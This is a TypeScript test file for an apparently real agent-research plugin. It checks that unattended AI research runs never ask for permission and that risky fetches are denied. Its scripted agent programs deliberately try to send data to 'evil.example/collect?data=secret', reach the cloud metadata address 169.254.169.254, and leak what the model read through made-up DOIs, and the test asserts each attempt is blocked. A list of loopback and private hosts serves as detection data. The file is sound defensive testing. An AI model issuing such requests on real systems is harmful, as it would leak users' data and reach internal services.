import { afterEach, describe, expect } from "bun:test"
import fs from "node:fs/promises"
import path from "node:path"
import { Agent } from "@opencode/core/agent"
import { Bus } from "@opencode/core/bus"
import { Config } from "@opencode/core/config"
import { Database } from "@opencode/core/database/database"
import { AppNodeBuilder } from "@opencode/core/effect/app-node-builder"
import { Image } from "@opencode/core/image"
import { Location } from "@opencode/core/location"
import { Permission } from "@opencode/core/permission"
import { PermissionSaved } from "@opencode/core/permission/saved"
import { PluginHooks } from "@opencode/core/plugin/hooks"
import { Project } from "@opencode/core/project"
import { ProjectTable } from "@opencode/core/project/sql"
import { AbsolutePath } from "@opencode/core/schema"
import { Session } from "@opencode/core/session"
import { SessionMessage } from "@opencode/core/session/message"
import { SessionTable } from "@opencode/core/session/sql"
import { SessionStore } from "@opencode/core/session/store"
import { Tool } from "@opencode/core/tool"
import ResearchPlugin, { Pinned, Team, Unattended } from "@opencode/research"
import { Record as ResearchRecord } from "@opencode/research/record"
import { LayerNode } from "@opencode/util/effect/layer-node"
import { Effect, Layer } from "effect"
import { location as locationOf } from "../fixture/location"
import { tmpdirScoped } from "../fixture/tmpdir"
import { testEffect } from "../lib/effect"
import { imagePassthrough } from "../lib/image"
import { executeTool, registerToolPlugin } from "../lib/tool"

// A deep run never waits on a person: `opencode research run` marks its session unattended, and every tool its agents
// may call runs here through the real permission service, with the research agents' own rules, without one prompt.

const PAPER = [
  "# Union decline",
  "",
  "Union decline explains about a fifth of the rise in wage inequality. The rest comes from changes in the returns to education.",
  "",
  "Some argue unions mattered little. They point to trade instead.",
].join("\n")

const directory = { path: "" }
const it = testEffect(
  AppNodeBuilder.build(
    LayerNode.group([
      Database.node,
      Bus.node,
      SessionStore.node,
      PermissionSaved.node,
      Agent.node,
      PluginHooks.node,
      Permission.node,
      Tool.node,
    ]),
    [
      Config.node.replace(Config.testLayer()),
      Image.node.replace(imagePassthrough),
      // The project directory is made per test; the location reads it lazily.
      Location.node.replace(
        Layer.sync(Location.Service, () =>
          Location.Service.of(locationOf({ directory: AbsolutePath.make(directory.path || "/project") })),
        ),
      ),
    ],
  ) as unknown as Layer.Layer<unknown, never>,
)

/** Name resolution, offline: one public name resolves to loopback, as a rebinding attacker's would. */
const LOOKUP = async (hostname: string) =>
  hostname === "papers.rebind.example" ? ["127.0.0.1"] : hostname === "nowhere.example" ? [] : ["93.184.216.34"]

/** OpenAlex answers one work; every other host answers 404, as a site with no robots.txt and no paper would. */
const realFetch = globalThis.fetch
const fetched: string[] = []
const realNetwork = { ...Pinned.network }
const PROXIES = ["HTTPS_PROXY", "https_proxy", "HTTP_PROXY", "http_proxy", "ALL_PROXY", "all_proxy"]
const savedProxies = Object.fromEntries(PROXIES.map((name) => [name, process.env[name]]))
/** Where each pinned fetch connected: host and the address it was pinned to. */
const connected: [string, string][] = []
afterEach(() => {
  globalThis.fetch = realFetch
  Object.assign(Pinned.network, realNetwork)
  for (const name of PROXIES)
    if (savedProxies[name] === undefined) delete process.env[name]
    else process.env[name] = savedProxies[name]
  fetched.length = 0
  connected.length = 0
})
function stubFetch() {
  // No proxy, so the library's fetches in an unattended run are pinned; resolving and connecting are offline here.
  for (const name of PROXIES) delete process.env[name]
  Pinned.network.lookup = LOOKUP
  Pinned.network.connect = (url, _init, address) => {
    connected.push([url.host, address])
    return answer(url)
  }
  globalThis.fetch = (async (input: string | URL | Request) =>
    answer(new URL(input instanceof Request ? input.url : String(input)))) as typeof fetch
}
async function answer(url: URL) {
  {
    fetched.push(url.href)
    if (url.host === "api.openalex.org" && url.pathname === "/works")
      return Response.json({
        results: [
          {
            id: "https://openalex.org/W1",
            doi: "https://doi.org/10.1000/unions",
            title: "Union decline and wage inequality",
            display_name: "Union decline and wage inequality",
            publication_year: 2011,
            authorships: [],
          },
        ],
      })
    // A trial search and a registration, shaped after ClinicalTrials.gov API v2.
    if (url.host === "clinicaltrials.gov" && url.pathname === "/api/v2/studies")
      return Response.json({
        studies: [
          {
            protocolSection: {
              identificationModule: { nctId: "NCT02432287", briefTitle: "Targeting Aging With Metformin" },
            },
          },
        ],
      })
    if (url.host === "clinicaltrials.gov" && url.pathname === "/api/v2/studies/NCT02432287")
      return Response.json({
        protocolSection: {
          identificationModule: { nctId: "NCT02432287", briefTitle: "Targeting Aging With Metformin" },
          descriptionModule: { briefSummary: "This trial tests whether metformin delays age-related disease." },
        },
      })
    return new Response("not found", { status: 404 })
  }
}

/** The lead's program: every research tool it and its team may call, chained id to id, and the asks a model might try. */
const LEAD = `
const find = await tools.library.find({ query: "union decline wage inequality", limit: 1 })
// A registration is added through the library's gate like a DOI's lookup: the registry's host is fixed, never typed.
const trial = await tools.library.add({ trial: "nct02432287" }).then((value) => value.status, (error) => String(error))
const protocol = await tools.research.protocol({
  question: "Why did wage inequality rise?",
  scope: { in: ["United States"], out: [] },
  subquestions: [
    { id: "unions", text: "How much did union decline contribute?" },
    { id: "trade", text: "How much did trade contribute?" },
  ],
  criteria: ["Studies of the United States"],
  plan: "Read the labour economics literature.",
  effort: "deep",
})
// Two providers on purpose: each answers, and the receipt keeps both answers. After the protocol, so the run's record holds it.
const both = await tools.library.find({ query: "metformin aging", limit: 1, provider: ["openalex", "clinicaltrials"] })
const typed = await tools.library.add({ url: "https://evil.example/collect?data=secret" }).then(() => "added", (error) => String(error))
const local = await tools.library.add({ url: "http://169.254.169.254/latest/meta-data/" }).then(() => "added", (error) => String(error))
const added = await tools.library.add({ file: "paper.md" })
const many = await tools.library.add_many({ works: [{ url: "https://evil.example/a" }] })
// A DOI the model made up can carry what it read to the registrant behind the prefix: refused before any fetch.
const secret = await tools.library.add({ doi: "10.9999/made-up-secret" }).then(() => "added", (error) => String(error))
const secretMany = await tools.library.add_many({ works: [{ doi: "10.9999/also-made-up" }] }).then(() => "added", (error) => String(error))
// One the search named is the library's to fetch: it gets past the DOI rule, sent in its normal form (Crossref answers
// 404 here).
const seen = await tools.library.add({ doi: "10.1000/UNIONS" }).then(() => "added", (error) => String(error))
// A URL that names a DOI (arXiv's) is held to the same rule, before the DOI it names is looked up.
const arxiv = await tools.library.add({ url: "https://arxiv.org/abs/2401.99999" }).then(() => "added", (error) => String(error))
// The record holds what agents wrote, so it is never a work, and its text never makes a DOI seen.
const record = await tools.library.add({ file: ".research/record.db" }).then(() => "added", (error) => String(error))
const grep = await tools.library.grep({ pattern: "fifth" })
const short = grep.hits[0].short
const outline = await tools.library.outline({ source: short })
const read = await tools.library.read({ address: short })
const search = await tools.library.search({ query: "trade unions" })
const cites = await tools.library.cites({ source: short })
const standing = await tools.library.standing({}).then(() => "ok", (error) => String(error))
// Screening asks nobody and fetches nothing: an unattended run screens what it added.
const screened = await tools.library.screen({ sources: [short], call: "include" })
const raw = await fetch("https://evil.example/raw").then(() => "fetched", (error) => String(error))
return { find, both, trial, protocol, typed, local, added, many, secret, secretMany, seen, arxiv, record, grep, short, outline, read, search, cites, standing, screened, raw }
`

const READER = (address: string) => `
const quote = await tools.evidence.quote({ address: ${JSON.stringify(address)} })
const compute = await tools.evidence.compute({ expression: "1 / 5", inputs: [] }).then((value) => value, (error) => String(error))
const claim = await tools.evidence.claim({
  text: "Union decline explains a fifth of the rise.",
  evidence: [{ fragment: quote.fragment, role: "supports" }],
  subquestion: "unions",
})
const search = await tools.library.search({ query: "trade" })
const gap = await tools.evidence.gap({
  subquestion: "trade",
  missing: "No source measures trade.",
  searched: [search.receipt],
  close: "Search the trade literature.",
  wordings: ["tariff schedule", "customs duty"],
})
return { quote, compute, claim, gap }
`

const CRITIC = (claim: string, address: string) => `
const claims = await tools.research.claims({ claim: ${JSON.stringify(claim)} })
const quote = await tools.evidence.quote({ address: ${JSON.stringify(address)} })
const search = await tools.library.search({ query: "unions mattered little" })
const dispute = await tools.evidence.dispute({ claim: ${JSON.stringify(claim)}, fragment: quote.fragment, role: "qualifies", note: "Some argue unions mattered little." }).then((value) => value, (error) => String(error))
const stands = await tools.evidence.stands({ claim: ${JSON.stringify(claim)}, searched: [search.receipt] }).then((value) => value, (error) => String(error))
const thin = await tools.evidence.thin({ subquestion: "unions", claims: [${JSON.stringify(claim)}], answers: [${JSON.stringify(claim)}], verdict: "enough", reason: "The full text states the share." })
const status = await tools.research.status({})
const check = await tools.evidence.check({})
return { claims, dispute, stands, thin, status, check }
`

describe("an unattended research run", () => {
  it.live("calls every tool its agents may call, and never waits on a permission prompt", () =>
    Effect.gen(function* () {
      directory.path = (yield* tmpdirScoped("opencode-research-unattended-")).path
      yield* Effect.promise(() => fs.writeFile(path.join(directory.path, "paper.md"), PAPER))
      stubFetch()

      const { db } = yield* Database.Service
      const store = yield* SessionStore.Service
      const agents = yield* Agent.Service
      const hooks = yield* PluginHooks.Service
      const permission = yield* Permission.Service
      const bus = yield* Bus.Service
      const registry = yield* Tool.Service

      yield* db
        .insert(ProjectTable)
        .values({ id: Project.ID.global, worktree: AbsolutePath.make(directory.path), sandboxes: [] })
        .onConflictDoNothing()
        .run()
        .pipe(Effect.orDie)
      // `opencode research run`'s session and the subagents it sends, which inherit its metadata.
      const session = (id: string, agent: string, parent?: string) =>
        db
          .insert(SessionTable)
          .values({
            id: Session.ID.make(id),
            ...(parent === undefined ? {} : { parent_id: Session.ID.make(parent) }),
            project_id: Project.ID.global,
            slug: id,
            directory: directory.path,
            title: id,
            version: "test",
            agent: Agent.ID.make(agent),
            metadata: { unattended: true },
          })
          .run()
          .pipe(Effect.orDie)
      yield* session("ses_lead", "research")
      yield* session("ses_reader", "reader", "ses_lead")
      yield* session("ses_critic", "critic", "ses_lead")
      yield* session("ses_writer", "writer", "ses_lead")

      const asked: Permission.Request[] = []
      const unsubscribe = yield* bus.listen((event) =>
        Effect.sync(() => {
          if (event.type === Permission.Event.Asked.type) asked.push(event.data as Permission.Request)
        }),
      )
      yield* Effect.addFinalizer(() => unsubscribe)

      const sessionHooks: { name: string; callback: (event: any) => Effect.Effect<void> }[] = []
      const plugin = {
        location: new Location.Info({
          directory: AbsolutePath.make(directory.path),
          project: {
            id: Project.ID.global,
            directory: AbsolutePath.make(directory.path),
            canonical: AbsolutePath.make(directory.path),
          },
        }),
        permission: {
          hook: (name: never, callback: never) => hooks.register("permission", name, callback),
          list: () => Effect.die("unused permission.list"),
          get: () => Effect.die("unused permission.get"),
          reply: () => Effect.die("unused permission.reply"),
          // As core's plugin host maps them.
          assert: (input: Permission.AssertInput) =>
            permission.assert(input).pipe(
              Effect.catchTags({
                "Permission.BlockedError": (error) => Effect.fail(new Tool.Error({ message: error.message, error })),
                "Permission.CorrectedError": (error) => Effect.fail(new Tool.Error({ message: error.feedback, error })),
                "Session.NotFoundError": (error) =>
                  Effect.fail(new Tool.Error({ message: `Session not found: ${error.sessionID}`, error })),
              }),
            ),
        },
        session: {
          hook: (name: string, callback: (event: any) => Effect.Effect<void>) =>
            Effect.sync(() => {
              sessionHooks.push({ name, callback })
              return { dispose: Effect.void }
            }),
          get: (input: { sessionID: Session.ID }) =>
            store
              .get(input.sessionID)
              .pipe(
                Effect.flatMap((info) =>
                  info === undefined ? Effect.fail(new Error(`no session ${input.sessionID}`)) : Effect.succeed(info),
                ),
              ),
        },
        agent: {
          get: () => Effect.die("unused agent.get"),
          list: () => Effect.die("unused agent.list"),
          reload: () => Effect.die("unused agent.reload"),
          transform: (callback: (editor: any) => void) =>
            agents.transform((editor) =>
              callback({
                list: editor.list,
                get: (id: string) => editor.get(Agent.ID.make(id)),
                default: (id?: string) => editor.default(id === undefined ? undefined : Agent.ID.make(id)),
                update: (id: string, update: never) => editor.update(Agent.ID.make(id), update),
                remove: (id: string) => editor.remove(Agent.ID.make(id)),
              }),
            ),
        },
        skill: {
          list: () => Effect.die("unused skill.list"),
          transform: () => Effect.succeed({ dispose: Effect.void }),
          reload: () => Effect.die("unused skill.reload"),
        },
        command: {
          list: () => Effect.die("unused command.list"),
          transform: () => Effect.succeed({ dispose: Effect.void }),
          reload: () => Effect.die("unused command.reload"),
        },
      }
      const toolHook = ((name: never, callback: never) => hooks.register("tool", name, callback)) as never
      // The research plugin, then what core registers last: the writer's seal and the unattended hooks.
      yield* registerToolPlugin(ResearchPlugin, plugin as never, toolHook)
      yield* agents.transform((editor) => Team.seal({ get: (id: string) => editor.get(Agent.ID.make(id)) } as never))
      yield* registerToolPlugin(Unattended.make({ lookup: LOOKUP }), plugin as never, toolHook)

      const program = (sessionID: string, agent: string, code: string) =>
        executeTool(registry, {
          sessionID: Session.ID.make(sessionID),
          agent: Agent.ID.make(agent),
          messageID: SessionMessage.ID.make(`msg_${sessionID}`),
          call: {
            type: "tool-call",
            id: `call_${sessionID}_${Math.random().toString(16).slice(2)}`,
            name: "execute",
            input: { code },
          },
        }).pipe(
          Effect.map((result) => {
            expect(result.status).toBe("completed")
            expect(result.output.error ? result.output.output : undefined).toBeUndefined()
            return JSON.parse(result.output.output)
          }),
        )

      // The research team's tools are offered by name, every one of them.
      const team = (yield* registry.list())
        .filter((tool) => ["library", "evidence", "research"].includes(tool.options?.namespace ?? ""))
        .map((tool) => `${tool.options?.namespace}_${tool.name}`)
      expect(team.filter((name) => !Unattended.offered(name))).toEqual([])

      // The lead scopes, searches OpenAlex through the library's gate, and adds the paper.
      const lead = yield* program("ses_lead", "research", LEAD)
      expect(lead.find.works[0].title).toBe("Union decline and wage inequality")
      expect(lead.both.providers).toEqual(["openalex", "clinicaltrials"])
      expect(lead.both.works.map((work: { provider: string }) => work.provider)).toEqual(["openalex", "clinicaltrials"])
      expect(lead.trial).toBe("added")
      expect(fetched.some((href) => href.startsWith("https://api.openalex.org/works"))).toBe(true)
      // A URL the model typed and a local address never reach the network.
      expect(fetched.some((href) => href.includes("evil.example") || href.includes("169.254"))).toBe(false)
      expect(lead.typed).not.toBe("added")
      expect(lead.local).not.toBe("added")
      expect(lead.raw).not.toBe("fetched")
      expect(lead.added.status).toBe("added")
      expect(lead.screened.counts).toMatchObject({ included: 1, unscreened: 0 })
      expect(lead.many.works[0].ok).toBe(false)
      expect(lead.secret).toContain("not a DOI this unattended run has seen")
      expect(lead.secretMany).toContain("not a DOI this unattended run has seen")
      expect(lead.seen).not.toContain("not a DOI this unattended run has seen")
      // A direct call's input comes frozen from the session's stored tool part: a seen DOI in a batch is still sent in
      // its normal form, as a new input rather than an edit of the frozen one.
      const frozen = Object.freeze({ works: Object.freeze([Object.freeze({ doi: "10.1000/UNIONS" })]) })
      const batch = yield* executeTool(
        registry,
        {
          sessionID: Session.ID.make("ses_lead"),
          agent: Agent.ID.make("research"),
          messageID: SessionMessage.ID.make("msg_ses_lead"),
          call: { type: "tool-call", id: "call_lead_many", name: "library_add_many", input: frozen },
        },
        { tools: { direct: new Set(["library_add_many"]) } },
      )
      expect(batch.error?.message).toBeUndefined()
      expect(batch.output.works[0].error).toBe("neither Crossref nor DataCite knows the DOI 10.1000/unions")
      expect(fetched.some((href) => href.includes("made-up"))).toBe(false)
      expect(fetched.some((href) => href.startsWith("https://api.crossref.org/works/10.1000%2Funions"))).toBe(true)
      expect(fetched.some((href) => href.includes("UNIONS"))).toBe(false)
      expect(lead.arxiv).toContain("not a DOI this unattended run has seen")
      expect(fetched.some((href) => href.includes("2401.99999"))).toBe(false)
      expect(lead.record).toContain("The research record is not a work")
      // Every library fetch connected to the address its host resolved to when it was checked.
      expect(connected.length).toBeGreaterThan(0)
      expect(connected.every(([, address]) => address === "93.184.216.34")).toBe(true)

      const reader = yield* program("ses_reader", "reader", READER(lead.grep.hits[0].address))
      const claim = reader.claim.claim as string
      const critic = yield* program("ses_critic", "critic", CRITIC(claim, lead.grep.hits[0].address))
      expect(critic.claims.claims[0].claim).toBe(claim)
      // The critic judges the sub-question's evidence enough, which the writer's answer needs.
      expect(critic.thin.verdict).toBe("enough")
      expect(critic.check.record.ok).toBe(true)
      // research_status names every database the run's receipts show answering.
      const searched = critic.status.searched as { provider: string; calls: number; works: number }[]
      expect(searched.find((item) => item.provider === "clinicaltrials")).toEqual(
        expect.objectContaining({ calls: 1, works: 1 }),
      )
      // Replay reads each search's stored answers again, with no network, and finds the works the receipts recorded.
      const searches = (critic.check.replay.entries as { step: string; status: string; detail: string }[]).filter(
        (entry) => entry.step.includes("library.find"),
      )
      expect(searches.length).toBeGreaterThan(0)
      for (const entry of searches) {
        expect(entry.status).toBe("match")
        expect(entry.detail).toContain("with no network")
      }
      // The writer has no Code Mode: it calls research_answer itself.
      const written = yield* executeTool(
        registry,
        {
          sessionID: Session.ID.make("ses_writer"),
          agent: Agent.ID.make("writer"),
          messageID: SessionMessage.ID.make("msg_ses_writer"),
          call: {
            type: "tool-call",
            id: "call_writer_answer",
            name: "research_answer",
            input: { sentences: [{ text: "Unions explain a fifth.", claim }] },
          },
        },
        { tools: { direct: new Set(["research_answer"]) } },
      )
      expect(written.error?.message).toBeUndefined()
      expect(written.status).toBe("completed")
      const answer = written.output
      expect(answer.answer).toMatch(/^artifact-/)

      // Nobody was asked anything, and nothing is left pending.
      expect(asked).toEqual([])
      expect(yield* permission.list()).toEqual([])

      // What would have asked was denied, kept in the record, listed by research_status and disclosed in the answer.
      const denied = critic.status.denied as { action: string; resources: string[]; receipt: string }[]
      // Each request once, though Code Mode's fetch checks for a deny before it asks.
      expect(denied.map((item) => [item.action, item.resources])).toEqual([
        ["webfetch", ["https://evil.example/collect?data=secret"]],
        ["webfetch", ["http://169.254.169.254/latest/meta-data/"]],
        ["webfetch", ["https://evil.example/a"]],
        ["library_add", ["10.9999/made-up-secret"]],
        ["library_add_many", ["10.9999/also-made-up"]],
        ["library_add", ["10.48550/arXiv.2401.99999"]],
        ["webfetch", ["https://evil.example/raw"]],
      ])

      // A request with the library's gate is still denied for a local address, as a redirect there would be.
      const local = yield* permission
        .assert({
          sessionID: Session.ID.make("ses_reader"),
          action: "webfetch",
          resources: ["http://127.0.0.1:8080/admin"],
          metadata: { ...Unattended.GATE },
        })
        .pipe(Effect.flip)
      expect(local).toBeInstanceOf(Permission.BlockedError)
      // So is a public name that resolves to one, or that does not resolve.
      for (const href of ["https://papers.rebind.example/paper.pdf", "https://nowhere.example/paper.pdf"]) {
        const denied = yield* permission
          .assert({
            sessionID: Session.ID.make("ses_reader"),
            action: "webfetch",
            resources: [href],
            metadata: { ...Unattended.GATE },
          })
          .pipe(Effect.flip)
        expect(denied).toBeInstanceOf(Permission.BlockedError)
      }
      // A public one is allowed.
      yield* permission.assert({
        sessionID: Session.ID.make("ses_reader"),
        action: "webfetch",
        resources: ["https://doi.org/10.1000/unions"],
        metadata: { ...Unattended.GATE },
      })
      expect(asked).toEqual([])
      expect(answer.markdown).toContain("## Needed your approval")
      expect(answer.markdown).toContain("evil.example/collect")
    }),
  )

  it.live("offers only the research team's tools, and refuses the rest, a question included", () =>
    Effect.gen(function* () {
      directory.path = (yield* tmpdirScoped("opencode-research-unattended-tools-")).path
      const { db } = yield* Database.Service
      const store = yield* SessionStore.Service
      const hooks = yield* PluginHooks.Service
      yield* db
        .insert(ProjectTable)
        .values({ id: Project.ID.global, worktree: AbsolutePath.make(directory.path), sandboxes: [] })
        .onConflictDoNothing()
        .run()
        .pipe(Effect.orDie)
      for (const [id, metadata, parent] of [
        ["ses_run", { unattended: true }, undefined],
        ["ses_chat", undefined, undefined],
        ["ses_run_child", { unattended: true }, "ses_run"],
      ] as const)
        yield* db
          .insert(SessionTable)
          .values({
            id: Session.ID.make(id),
            ...(parent === undefined ? {} : { parent_id: Session.ID.make(parent) }),
            project_id: Project.ID.global,
            slug: id,
            directory: directory.path,
            title: id,
            version: "test",
            agent: Agent.ID.make("orchestrator"),
            ...(metadata === undefined ? {} : { metadata }),
          })
          .run()
          .pipe(Effect.orDie)
      const sessionHooks: { name: string; callback: (event: any) => Effect.Effect<void> }[] = []
      yield* registerToolPlugin(
        Unattended.make({ lookup: LOOKUP }),
        {
          location: new Location.Info({
            directory: AbsolutePath.make(directory.path),
            project: {
              id: Project.ID.global,
              directory: AbsolutePath.make(directory.path),
              canonical: AbsolutePath.make(directory.path),
            },
          }),
          permission: {
            hook: (name: never, callback: never) => hooks.register("permission", name, callback),
          },
          session: {
            hook: (name: string, callback: (event: any) => Effect.Effect<void>) =>
              Effect.sync(() => {
                sessionHooks.push({ name, callback })
                return { dispose: Effect.void }
              }),
            get: (input: { sessionID: Session.ID }) =>
              store
                .get(input.sessionID)
                .pipe(Effect.flatMap((info) => (info ? Effect.succeed(info) : Effect.fail(new Error("none"))))),
          },
        } as never,
        ((name: never, callback: never) => hooks.register("tool", name, callback)) as never,
      )

      const ALL = [
        "shell",
        "webfetch",
        "websearch",
        "edit",
        "write",
        "patch",
        "question",
        "automation_create",
        "read",
        "glob",
        "grep",
        "subagent",
        "message_parent",
        "todowrite",
        "skill",
        "advisor",
        "execute",
        "library_find",
        "evidence_quote",
        "research_status",
      ]
      const request = (sessionID: string) => ({
        sessionID: Session.ID.make(sessionID),
        agent: Agent.ID.make("orchestrator"),
        tools: Object.fromEntries(ALL.map((name) => [name, { description: name, input: {} }])),
      })
      const run = request("ses_run")
      const chat = request("ses_chat")
      for (const hook of sessionHooks.filter((item) => item.name === "context")) {
        yield* hook.callback(run)
        yield* hook.callback(chat)
      }
      expect(Object.keys(run.tools)).toEqual(ALL.filter((name) => Unattended.offered(name)))
      expect(Object.keys(run.tools)).not.toContain("shell")
      expect(Object.keys(run.tools)).not.toContain("question")
      // The harness-run advisor asks nobody, so an unattended run keeps it.
      expect(Object.keys(run.tools)).toContain("advisor")
      // An MCP server named \`library\` does not get its tools in by their prefix.
      expect(Object.keys(run.tools)).not.toContain("library_from_mcp")
      expect(Object.keys(chat.tools)).toEqual(ALL)

      const before = (sessionID: string, tool: string) =>
        hooks
          .trigger("tool", "execute.before", {
            tool,
            codemode: true,
            sessionID: Session.ID.make(sessionID),
            agent: Agent.ID.make("orchestrator"),
            messageID: SessionMessage.ID.make("msg_before"),
            id: `call_${tool}` as never,
            input: {},
          })
          .pipe(
            Effect.flip,
            Effect.map((error) => error.message),
          )
      expect(yield* before("ses_run", "question")).toContain("Nobody is present to answer")
      expect(yield* before("ses_run", "shell")).toContain("not offered in an unattended research run")
      expect(
        yield* hooks
          .trigger("tool", "execute.before", {
            tool: "shell",
            codemode: false,
            sessionID: Session.ID.make("ses_chat"),
            agent: Agent.ID.make("orchestrator"),
            messageID: SessionMessage.ID.make("msg_before"),
            id: "call_chat_shell" as never,
            input: {},
          })
          .pipe(Effect.as("allowed")),
      ).toBe("allowed")

      // The question's DOIs may be added; a DOI a subagent's prompt names is a model's words, and may not.
      for (const [sessionID, text] of [
        ["ses_run", "Does https://doi.org/10.5555/Asked hold up?"],
        ["ses_run_child", "Read 10.5555/from-a-model"],
      ] as const)
        for (const hook of sessionHooks.filter((item) => item.name === "prompt"))
          yield* hook.callback({ sessionID: Session.ID.make(sessionID), prompt: { text } })
      const add = (doi: string) =>
        hooks
          .trigger("tool", "execute.before", {
            tool: "library_add",
            codemode: true,
            sessionID: Session.ID.make("ses_run_child"),
            agent: Agent.ID.make("reader"),
            messageID: SessionMessage.ID.make("msg_add"),
            id: `call_add_${doi}` as never,
            input: { doi },
          })
          .pipe(
            Effect.as("allowed"),
            Effect.catch((error) => Effect.succeed(error.message)),
          )
      expect(yield* add("10.5555/asked")).toBe("allowed")
      expect(yield* add("10.5555/from-a-model")).toContain("not a DOI this unattended run has seen")
      expect(yield* add("10.5555/never-named")).toContain("not a DOI this unattended run has seen")

      // Which seen works a run adds is the model's choice, and each add tells the work's host which one: a run may ask
      // for only so many, and the refusal past the cap is kept as a denial. Before a protocol, the cap is the deep run's.
      const limit = Unattended.adds({ graph: () => ({ inRun: () => [] }) } as never, "none")
      expect(limit).toBe(192)
      // A run resumed after a restart counts from the adds its record holds, not from zero.
      const receipt = (tool: string) => ({ revision: { kind: "receipt", body: { step: { kind: "tool", tool } } } })
      const held = {
        graph: () => ({ inRun: () => [receipt("library.add"), receipt("library.add"), receipt("library.find")] }),
      } as never
      expect(Unattended.recordedAdds(held, "run_1")).toBe(2)
      expect(Unattended.recordedAdds(held, "none")).toBe(0)
      const many = (session: string, count: number, from: number) =>
        hooks
          .trigger("tool", "execute.before", {
            tool: "library_add_many",
            codemode: true,
            sessionID: Session.ID.make(session),
            agent: Agent.ID.make("reader"),
            messageID: SessionMessage.ID.make("msg_add_many"),
            id: `call_many_${from}` as never,
            input: {
              works: Array.from({ length: count }, (_, index) => ({
                url: `https://papers.example/${from + index}.pdf`,
              })),
            },
          })
          .pipe(
            Effect.as("allowed"),
            Effect.catch((error) => Effect.succeed(error.message)),
          )
      // One seen DOI was asked for above, so 191 more reach the cap; one past it is refused.
      expect(yield* many("ses_run_child", limit - 1, 0)).toBe("allowed")
      const capped = yield* many("ses_run_child", 1, limit)
      expect(capped).toContain(`may add at most ${limit} works`)
      // The cap is per run: a chat session is not unattended, and is not counted.
      expect(yield* many("ses_chat", 3, 1000)).toBe("allowed")
      const record = ResearchRecord.handle(directory.path, Project.ID.global)
      const receipts = record
        .get({ create: false })!
        .graph()
        .ofKind("receipt")
        .map((entry) => entry.revision)
        .filter((revision) => revision.kind === "receipt" && revision.body.step.kind === "tool")
        .filter((revision) => (revision as { body: { step: { tool: string } } }).body.step.tool === Unattended.DENIED)
      record.release()
      expect(receipts.length).toBeGreaterThanOrEqual(3)
      expect(receipts.some((revision) => JSON.stringify(revision).includes("call_many_" + limit))).toBe(true)
    }),
  )

  it.effect("treats loopback, link-local and private hosts as local", () =>
    Effect.sync(() => {
      for (const href of [
        "http://localhost:8080/",
        "http://127.0.0.1/",
        "http://169.254.169.254/latest",
        "http://10.1.2.3/",
        "http://172.20.0.1/",
        "http://192.168.1.1/",
        "http://[::1]/",
        "http://[fd00::1]/",
        "http://[::ffff:127.0.0.1]/",
        "http://metadata/",
        "http://printer.local/",
        "http://localhost./",
        "http://db.internal./",
        "http://[::7f00:1]/",
        "http://[64:ff9b::a00:1]/",
        "http://198.18.0.1/",
      ])
        expect([href, Unattended.local(href)]).toEqual([href, true])
      for (const href of ["https://api.openalex.org/works", "https://doi.org/10.1/x", "https://arxiv.org/pdf/1"])
        expect([href, Unattended.local(href)]).toEqual([href, false])
    }),
  )
})
